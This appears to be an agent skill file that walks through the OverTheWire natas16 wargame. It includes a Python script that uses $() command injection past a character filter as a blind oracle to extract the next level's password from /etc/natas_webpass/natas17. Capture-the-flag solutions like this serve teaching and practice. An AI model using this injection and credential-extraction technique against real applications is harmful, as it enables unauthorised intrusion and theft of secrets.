---
name: natas-16
description: >-
  Use when solving OverTheWire natas16: given natas16 credentials, exploit the
  command-injection oracle in grep -i "$key" dictionary.txt (which filters ; | &
  ` ' " but allows $()) to binary-search natas17's password one character at a
  time, and print it.
---
# natas16

Solve OverTheWire **natas16** and print **natas17's** password.

## Weakness

The search form runs:

```php
if(preg_match('/[;|&`\'"]/',$key)) { print "Input contains an illegal character!"; }
else { passthru("grep -i \"$key\" dictionary.txt"); }
```

It blocks `; | & ` ' "` but still allows **`$(...)` command substitution**. So we can
run an inner command inside the outer `grep`. The page gives no direct output of
the inner command, but we turn it into a **blind oracle** using a word that is
known to be in `dictionary.txt` (e.g. `African`).

## Approach

Inject:

```
$(grep ^<known>[<charset slice>] /etc/natas_webpass/natas17)African
```

- If the inner `grep` **matches** (the password's next char is in the slice), it
  returns the whole password, so the outer command becomes
  `grep -i "<password>African" dictionary.txt` → **no output** (that combined
  string isn't a dictionary word), so `African` is **absent**.
- If the inner `grep` **fails**, the subshell is empty, so the outer command is
  `grep -i "African" dictionary.txt` → `African` **appears**.

So `African` missing ⇔ the next char is in the slice. **Binary-search** the
charset (digits + upper + lower) per position (~6 requests/char). The inner
`grep` is case-sensitive, so the recovered password is exact.

Positional variant: `$(cut -c <col> /etc/natas_webpass/natas17)` extracts the character at a given column, so you can test it directly instead of growing a `^<known>` prefix.

## Run

Inputs: natas16 username and password. On this setup the natas hosts are only
reachable from the user's desktop (machine x1c), so run the script there.

```bash
python3 solve.py <natas16_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, string, urllib.request, urllib.parse, base64

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas16_password>")
URL  = 'http://natas16.natas.labs.overthewire.org/index.php'
AUTH = base64.b64encode(f'natas16:{PW}'.encode()).decode()
CHARSET = string.digits + string.ascii_uppercase + string.ascii_lowercase
ORACLE  = 'African'   # a word present in dictionary.txt

def inner_matches(known, slice_chars):
    # True if the password's next char is in slice_chars
    needle = f'$(grep ^{known}[{slice_chars}] /etc/natas_webpass/natas17){ORACLE}'
    q = urllib.parse.urlencode({'needle': needle, 'submit': 'Search'})
    req = urllib.request.Request(URL + '?' + q)
    req.add_header('Authorization', 'Basic ' + AUTH)
    body = urllib.request.urlopen(req, timeout=30).read().decode(errors='replace')
    return ORACLE not in body   # ORACLE gone => inner grep matched

def find_char(known):
    lo, hi = 0, len(CHARSET)
    if not inner_matches(known, CHARSET):   # no next char => past the end
        return None
    while hi - lo > 1:
        mid = (lo + hi) // 2
        if inner_matches(known, CHARSET[lo:mid]):
            hi = mid
        else:
            lo = mid
    return CHARSET[lo]

pw = ''
for _ in range(32):
    c = find_char(pw)
    if c is None:
        break
    pw += c
print(pw)
```

## Verify

Confirm the recovered password authenticates to natas17 (expect HTTP 200):

```bash
curl -s -o /dev/null -w "%{http_code}\n" -u "natas17:<printed_password>" \
  http://natas17.natas.labs.overthewire.org/index.php
```
